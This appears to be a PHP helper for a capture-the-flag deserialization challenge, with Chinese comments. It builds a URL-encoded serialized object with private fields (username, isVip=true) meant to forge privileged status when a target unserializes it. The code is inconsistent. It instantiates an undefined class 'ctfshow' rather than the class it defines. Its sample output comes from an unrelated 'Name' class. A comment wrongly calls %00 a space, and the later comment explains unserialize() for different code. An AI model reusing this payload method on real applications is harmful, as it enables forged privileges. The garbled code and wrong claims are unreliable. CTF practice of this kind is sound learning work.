
<?php
 
class ctfShowUser{
	private $username='nanoda';
	private $isVip=true;
}
 
$select = new ctfshow();

$res = serialize(@$select);
echo $res;
echo "\n";  
echo urlencode($res);
#结果如：O:4:"Name":2:{s:14:"Nameusername";s:5:"admin";s:14:"Namepassword";s:3:"100";}
#要加%00（也就是空格）
#O:4:"Name":2:{s:14:"%00Name%00username";s:5:"admin";s:14:"%00Name%00password";s:3:"100";}

?>
<?php
/*
$select = new Name();
这段代码创建了一个名为$select的新对象，该对象是通过调用Name类的构造函数来实例化的
1. 创建一个新的对象$select。 
2. 使用关键字new来实例化对象。 
3. 实例化对象时调用Name类的构造函数，该构造函数可能包含一些初始化代码或设置对象的初始状态。 
 
总结：这段代码创建了一个新的Name对象$select，并调用了该对象的构造函数来初始化对象。
 

 
$res=unserialize(@$select);
这段代码的作用是将一个字符串反序列化为一个PHP变量。 
 
代码的步骤如下： 
1. @$select 表示选择变量$select的值，如果$select存在则取其值，否则返回空值。 
2. unserialize() 函数将字符串反序列化为一个PHP变量。 
3. 将反序列化后的结果赋值给$res变量。
*/
?>
